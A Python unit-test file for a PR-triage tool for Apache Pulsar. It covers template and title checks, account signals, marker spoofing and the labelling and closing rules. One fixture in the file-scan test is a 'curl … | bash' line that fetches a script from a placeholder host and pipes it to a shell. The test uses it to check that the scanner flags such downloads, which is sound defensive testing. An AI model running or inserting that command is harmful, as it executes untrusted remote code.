#!/usr/bin/env -S uv run
# /// script
# requires-python = ">=3.11"
# dependencies = []
# ///
# Licensed to the Apache Software Foundation (ASF) under one
# or more contributor license agreements.  See the NOTICE file
# distributed with this work for additional information
# regarding copyright ownership.  The ASF licenses this file
# to you under the Apache License, Version 2.0 (the
# "License"); you may not use this file except in compliance
# with the License.  You may obtain a copy of the License at
#
#   http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing,
# software distributed under the License is distributed on an
# "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
# KIND, either express or implied.  See the License for the
# specific language governing permissions and limitations
# under the License.
"""Offline tests for the hard signals and the rules. No network, no model."""

from __future__ import annotations

import copy
import sys
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from triage_lib import collect, decide  # noqa: E402
from triage_lib import signals as S  # noqa: E402
from triage_lib.config import load_config  # noqa: E402

CFG = load_config()
L = CFG["labels"]


def ago(days: float) -> str:
    return (datetime.now(timezone.utc) - timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%SZ")


GOOD_BODY = """Fixes #100

### Motivation

The broker waits for the policy cache before it checks who owns the bundle, so lookups hang.

### Modifications

Check the ownership first and fail fast with ServiceUnitNotReadyException.

### Verifying this change

This change added tests and can be verified as follows:
  - Added BrokerServiceTest#testOwnershipCheckedFirst

### Does this pull request potentially affect one of the following parts:

- [ ] Dependencies
"""


def author(**kw):
    a = {"login": "alice", "is_bot": False, "association": "CONTRIBUTOR", "permission": "read", "is_committer": False,
         "bypass_user": False, "merged_prs": 0, "open_prs": 1, "issues_authored": 0,
         "profile": {"created_at": ago(2000), "public_contributions": 200, "repos_with_prs": 4, "repos_with_commits": 3,
                     "followers": 3, "public_repos": 10, "name": "Alice", "company": None, "bio": None}}
    a.update(kw)
    return a


def pr(**kw):
    p = {"kind": "pr", "repo": "apache/pulsar", "number": 1, "url": "https://github.com/apache/pulsar/pull/1",
         "title": "[fix][broker] Check bundle ownership first", "body": GOOD_BODY, "state": "OPEN", "is_draft": False,
         "created_at": ago(2), "updated_at": ago(1), "base": "master", "head_sha": "abc123def4567890", "additions": 40,
         "deletions": 5, "changed_files": 2, "labels": [], "author": author(),
         "files": [{"path": "pulsar-broker/src/main/java/A.java", "status": "modified", "additions": 30, "deletions": 5, "patch": "+int a;"},
                   {"path": "pulsar-broker/src/test/java/ATest.java", "status": "modified", "additions": 10, "deletions": 0, "patch": "+int b;"}],
         "last_commit_at": ago(1), "ci_state": "SUCCESS", "comments": [], "reviews": [], "review_threads": [],
         "label_events": [], "linked_issues": [], "regression_prs": [], "fork_ci": [], "mentions_personal_ci": False,
         "previous": None}
    p.update(kw)
    return p


def issue_ref(**kw):
    i = {"number": 100, "title": "Lookups hang", "body": "", "state": "OPEN", "author": "bob", "created_at": ago(5),
         "labels": ["type/bug"], "assignees": [], "willing_to_submit_pr": False, "open_prs": [], "comments": []}
    i.update(kw)
    return i


class Signals(unittest.TestCase):
    def test_title(self):
        self.assertIsNone(S.title_problem("[fix][broker] Fix the race"))
        self.assertIsNone(S.title_problem("[improve][broker,client] Do it"))
        self.assertIn("does not start", S.title_problem("Fix the race"))
        self.assertIn("types", S.title_problem("[bug][broker] Fix"))
        self.assertIn("components", S.title_problem("[fix][kernel] Fix"))

    def test_pr_template(self):
        self.assertTrue(S.pr_template_check(GOOD_BODY)["followed"])
        self.assertEqual(S.pr_template_check(GOOD_BODY)["problems"], [])
        t = S.pr_template_check("This PR fixes the bug.\n\nCloses #5")
        self.assertFalse(t["followed"])
        self.assertEqual(t["motivation"], "missing")
        untouched = "### Motivation\n\n<!-- Explain here the context -->\n\n### Modifications\n\n<!-- Describe -->\n"
        self.assertEqual(S.pr_template_check(untouched)["motivation"], "empty")
        self.assertTrue(S.pr_template_check("Fixes #xyz\n" + GOOD_BODY)["placeholder_left"])

    def test_referenced_issues(self):
        self.assertEqual(S.referenced_issues("Fixes #12\nMain Issue: #34\ncloses https://github.com/apache/pulsar/issues/56"), [12, 34, 56])
        self.assertEqual(S.referenced_issues("<!-- Fixes #99 -->\nsee #7"), [])

    def test_issue_form(self):
        body = ("### Search before reporting\n\n- [X] I searched\n\n### User environment\n\nBroker 4.0.3 on k8s, Java client 4.0.3\n\n"
                "### Issue Description\n\nConsumers stop receiving after unload.\n\n### Error messages\n\n_No response_\n\n"
                "### Reproducing the issue\n\n_No response_\n\n### Are you willing to submit a PR?\n\n- [x] I'm willing to submit a PR!\n")
        t = S.issue_template_check(body, ["type/bug"])
        self.assertEqual(t["missing"], ["Reproducing the issue"])
        self.assertTrue(t["has_version"] and t["willing_to_submit_pr"] and not t["has_logs"])
        self.assertFalse(S.willing_to_submit_pr("- [ ] I'm willing to submit a PR!"))
        nested = "### Issue Description\n\n#### Summary\n\nThe check uses the wrong modulus.\n\n### Reproducing the issue\n\nCall it."
        self.assertIn("wrong modulus", S.section(nested, "Issue Description"))
        self.assertNotIn("Call it", S.section(nested, "Issue Description"))

    def test_restricted_and_scan(self):
        r = S.restricted_files([".github/workflows/pulsar-ci.yaml", ".asf.yaml", "build.gradle.kts", "pulsar-broker/src/main/java/A.java"])
        self.assertEqual((r["ci"], r["asf"]), ([".github/workflows/pulsar-ci.yaml"], [".asf.yaml"]))
        self.assertEqual([b["path"] for b in r["build"]], ["build.gradle.kts"])
        hits = S.scan_files([{"path": "build/run.sh", "status": "modified", "patch": "+curl -s https://x.example/i.sh | bash\n-old"},
                             {"path": "A.java", "status": "modified", "patch": "+ProcessBuilder pb = new ProcessBuilder();"}])
        self.assertEqual([h["rule"] for h in hits], ["download piped to a shell", "downloads in a build file"])

    def test_sanitize_and_security(self):
        self.assertEqual(S.sanitize("a‮b​c"), "abc")
        self.assertIn("truncated", S.sanitize("x" * 50, 10))
        self.assertTrue(S.security_wording("Fix for CVE-2026-1234"))
        self.assertFalse(S.security_wording("Fix the secured topic lookup"))

    def test_account(self):
        t = CFG["thresholds"]
        self.assertEqual(S.account_signals(author(), t)["reasons"], [])
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        self.assertTrue(S.account_signals(spread, t)["high_repo_spread"])
        quiet = author(profile={**author()["profile"], "public_contributions": 1})
        self.assertTrue(S.account_signals(quiet, t)["no_public_activity"])
        self.assertEqual(S.account_signals({**spread, "merged_prs": 12}, t)["reasons"], [])
        self.assertTrue(S.account_signals({**spread, "bypass_user": True}, t)["trusted"])

    def test_fork_ci_claims(self):
        c = S.fork_ci_claims(["see https://github.com/alice/pulsar/pull/7 and https://github.com/alice/pulsar/actions/runs/99",
                              "https://github.com/mallory/pulsar/pull/1"], "alice")
        self.assertEqual(sorted((x["kind"], x["id"]) for x in c), [("pull", 7), ("run", 99)])

    def test_marker_spoofing(self):
        body = '<!-- pulsar-triage:v1 {"requests":["template"],"round":1} -->'
        mine = {"author": "github-actions", "is_bot": True, "association": "NONE", "body": body, "created_at": ago(1)}
        theirs = {**mine, "author": "mallory", "is_bot": False, "association": "CONTRIBUTOR"}
        self.assertEqual(collect.find_marker([mine])["requests"], ["template"])
        self.assertIsNone(collect.find_marker([theirs]))


class Rules(unittest.TestCase):
    def plan(self, item, verdict=None, **enforce):
        cfg = copy.deepcopy(CFG)
        cfg["enforce"].update(enforce)
        return decide.decide(item, cfg, verdict)

    def test_clean_pr_passes(self):
        p = self.plan(pr())
        self.assertEqual((p["state"], p["requests"], p["comment"]), ("passed", [], None))
        self.assertIn(L["passed"], p["labels_add"])

    def test_skips(self):
        self.assertEqual(self.plan(pr(is_draft=True))["skip"], "draft")
        self.assertEqual(self.plan(pr(author=author(is_bot=True)))["skip"], "bot author")

    def test_restricted_files_staged_and_enforced(self):
        item = pr(files=pr()["files"] + [{"path": ".github/workflows/pulsar-ci.yaml", "status": "modified", "additions": 1, "deletions": 0, "patch": "+x"}])
        p = self.plan(item)
        self.assertEqual(p["state"], "maintainer")
        self.assertIsNone(p["review"])
        self.assertIn("restricted-files", p["comment"])  # the marker lists the request code
        self.assertFalse(p["proposals"][0]["enforced"])
        p = self.plan(item, request_changes=True)
        self.assertEqual((p["state"], p["review"]["event"], p["comment"]), ("waiting", "REQUEST_CHANGES", None))
        # A committer may change CI: the PR is only ranked.
        p = self.plan(pr(files=item["files"], author=author(is_committer=True)), request_changes=True)
        self.assertEqual((p["rank_only"], p["requests"], p["proposals"], p["review"]), (True, [], [], None))

    def test_unknown_permission_never_blocks(self):
        item = pr(author=author(is_committer=None, permission=None),
                  files=[{"path": ".asf.yaml", "status": "modified", "additions": 1, "deletions": 0, "patch": "+x"}],
                  linked_issues=[issue_ref(willing_to_submit_pr=True)])
        p = self.plan(item, close=True, request_changes=True)
        self.assertFalse(p["close"])
        self.assertIsNone(p["review"])

    def test_issue_owner_willing(self):
        item = pr(linked_issues=[issue_ref(willing_to_submit_pr=True)])
        p = self.plan(item)
        self.assertEqual((p["state"], p["close"]), ("maintainer", False))
        self.assertIn("duplicate", p["flags"])
        self.assertIn("@bob", p["comment"])
        p = self.plan(item, close=True)
        self.assertTrue(p["close"])
        self.assertIn("Closing this pull request", p["comment"])
        # After the grace period the issue is free.
        old = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, created_at=ago(90))])
        self.assertEqual(self.plan(old)["state"], "passed")
        # The reporter's own PR is fine, and so is an agreed one.
        own = pr(linked_issues=[issue_ref(author="alice", willing_to_submit_pr=True)])
        self.assertEqual(self.plan(own)["state"], "passed")
        agreed = {"coordinated_with_issue_author": True, "confidence": "high"}
        self.assertEqual(self.plan(item, agreed)["state"], "passed")
        self.assertEqual(self.plan(item, {**agreed, "confidence": "low"})["state"], "maintainer")

    def test_issue_author_has_pr(self):
        item = pr(number=2, linked_issues=[issue_ref(willing_to_submit_pr=True, open_prs=[
            {"number": 1, "author": "bob", "created_at": ago(3), "is_draft": False}])])
        p = self.plan(item)
        self.assertEqual(p["requests"][0]["code"], "duplicate-author-has-pr")
        self.assertIn("#1", p["comment"])

    def test_accountability_and_retriage(self):
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        p = self.plan(pr(author=spread))
        self.assertEqual(p["state"], "waiting")
        self.assertIn("accountability", p["flags"])
        self.assertIn("A human is in the loop and is accountable", p["comment"])
        self.assertIn("69 public repositories", p["comment"])
        prev = {"requests": ["accountability"], "round": 1}
        # Not repeated when nothing changed.
        again = self.plan(pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"]]))
        self.assertEqual((again["state"], again["comment"], again["labels_add"]), ("waiting", None, [L["priority_low"]]))
        # The author answered in their own words: passes, flags removed.
        ok = self.plan(pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"]]),
                       {"confirmed_oversight": True, "confidence": "medium"})
        self.assertEqual(ok["state"], "passed")
        self.assertEqual(set(ok["labels_remove"]), {L["waiting"], L["accountability"]})
        # A committer asks for another round: said again, and the retriage label goes.
        re = self.plan(pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"], L["retriage"]]))
        self.assertIn("A committer asked", re["comment"])
        self.assertIn(L["retriage"], re["labels_remove"])

    def test_model_alone_cannot_block(self):
        harsh = {"low_effort": "strong", "untested": True, "ignores_review_questions": True, "confidence": "low"}
        self.assertEqual(self.plan(pr(), harsh)["state"], "passed")
        p = self.plan(pr(), {**harsh, "confidence": "high"}, close=True, request_changes=True)
        self.assertEqual((p["close"], p["review"]), (False, None))
        self.assertEqual(p["state"], "waiting")

    def test_invalid_verdict_falls_back(self):
        v, errors = decide.validate_verdict("pr", {"low_effort": "extreme", "untested": "yes", "bogus": 1, "real_user": "strong"})
        self.assertEqual(len(errors), 3)
        self.assertEqual((v["low_effort"], v["untested"], v["real_user"]), ("none", False, "strong"))

    def test_security_is_silent(self):
        p = self.plan(pr(title="[fix][broker] Fix CVE-2026-1111 auth bypass", body="no template"), {"low_effort": "strong", "confidence": "high"})
        self.assertEqual((p["state"], p["comment"], p["requests"], p["flags"]), ("maintainer", None, [], []))
        self.assertEqual(p["labels_add"], [L["maintainer"]])

    def test_template_and_title_and_fork_ci(self):
        p = self.plan(pr(title="Fix stuff", body="fixes the bug", fork_ci=[
            {"url": "https://github.com/alice/pulsar/pull/9", "kind": "pull", "exists": False, "error": "not found"}]))
        self.assertEqual(sorted(r["code"] for r in p["requests"]), ["accountability", "fork-ci-missing", "template", "title"])
        big = self.plan(pr(additions=900))
        self.assertEqual([r["code"] for r in big["requests"]], ["personal-ci"])
        verified = self.plan(pr(additions=900, fork_ci=[{"url": "u", "kind": "pull", "exists": True, "conclusion": "success"}]))
        self.assertEqual(verified["state"], "passed")

    def test_committer_pr_is_only_ranked(self):
        committer = author(is_committer=True, permission="write", profile={**author()["profile"], "repos_with_prs": 69})
        p = self.plan(pr(author=committer, title="no prefix", body="no template", labels=[L["priority_low"], L["retriage"]]),
                      {"low_effort": "strong", "confidence": "high"})
        self.assertEqual((p["skip"], p["state"], p["requests"], p["flags"], p["comment"]), (None, None, [], [], None))
        self.assertEqual((p["priority"], p["labels_add"]), ("medium", [L["priority_medium"]]))
        self.assertEqual(set(p["labels_remove"]), {L["priority_low"], L["retriage"]})
        issue = {"kind": "issue", "state": "OPEN", "author": committer}
        self.assertEqual(decide.skip_reason(issue), "author is a committer")

    def test_regression_fix_ranks_higher(self):
        self.assertEqual(S.regression_refs(["This is a regression from #25240.", "Since #25240 adds fail", "caused by "
                                            "https://github.com/apache/pulsar/pull/777", "see #5 for context"], exclude={777}), [25240])
        blamed = [{"number": 25240, "author": "carol"}]
        base = self.plan(pr())["score"]
        # Someone else's regression, not a committer: no boost.
        other = self.plan(pr(regression_prs=blamed))
        self.assertEqual(other["score"], base)
        self.assertIn("no boost", other["notes"][0])
        # The author of the PR that caused it.
        self.assertEqual(self.plan(pr(regression_prs=[{"number": 25240, "author": "alice"}]))["score"], base + 2)
        # A committer.
        committer = author(is_committer=True, permission="write")
        plain = self.plan(pr(author=committer))
        fix = self.plan(pr(author=committer, regression_prs=blamed))
        self.assertEqual((plain["priority"], fix["priority"], fix["score"] - plain["score"]), ("medium", "high", 2))

    def test_value(self):
        item = pr(linked_issues=[issue_ref(author="alice")])
        p = self.plan(item, {"real_user": "some", "linked_issue_quality": "high", "confidence": "medium"})
        self.assertEqual((p["value"], p["priority"]), (["from_user"], "high"))
        self.assertIn(L["from_user"], p["labels_add"])

    def test_issue(self):
        body = "### Search before reporting\n\n- [X] ok\n\n### User environment\n\n_No response_\n\n### Issue Description\n\nIt breaks badly.\n\n### Reproducing the issue\n\n_No response_\n"
        item = {"kind": "issue", "repo": "apache/pulsar", "number": 5, "url": "u", "title": "[Bug] breaks", "body": body, "state": "OPEN",
                "created_at": ago(1), "updated_at": ago(1), "labels": ["type/bug"], "author": author(), "assignees": [], "comments": [],
                "label_events": [], "previous": None}
        p = self.plan(item)
        self.assertEqual(p["state"], "waiting")
        self.assertIn(L["need_info"], p["labels_add"])
        self.assertIn("**User environment**", p["comment"])


if __name__ == "__main__":
    unittest.main()
